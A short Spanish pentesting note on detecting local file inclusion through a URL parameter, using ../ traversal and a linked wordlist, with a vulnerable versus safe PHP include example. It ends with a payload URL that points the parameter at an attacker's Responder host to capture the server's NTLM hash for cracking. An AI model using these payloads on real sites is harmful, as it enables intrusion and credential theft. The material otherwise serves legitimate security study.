Cuando tenemos una Url del siguiente tipo:

`https://example-site.com/?module=contact.php`

Puede ser interesante comprobar si existe la posibilidad de dar un valor detras del signo "=".
Probaremos intentanto ir a la raiz ../../../../ y poniendo nuestra ruta, podemos poner tantos  ../ como queramos ya que una vez en la raiz no puede retroceder más.

_[WordLisrt LFI](https://github.com/rdebikkhu/OSCP/wiki/WordList-LFI) de rutas a archivo interesantes para comprobar._

![ejemplo de error que indica que puede ser vulnerable](https://websistent.com/wp-content/uploads/2010/10/error_in_require_function.png)

Código vulnerable:

`include $_GET[‘pagina’];`


Codigo NO vulnerable:


`include(‘pagina.php’);`

Una vez detectada, podemos usar "Responder" para capturar el hash ntlm.
Para esto tenemos que poner responder a la escucha, y en vistar la web para que se comunique con nuestro responder a la escucha.

`https://example-site.com/?module=[IP responder]\loquesea`

En ese momento puede capturar el hash para intentar ser desencriptado.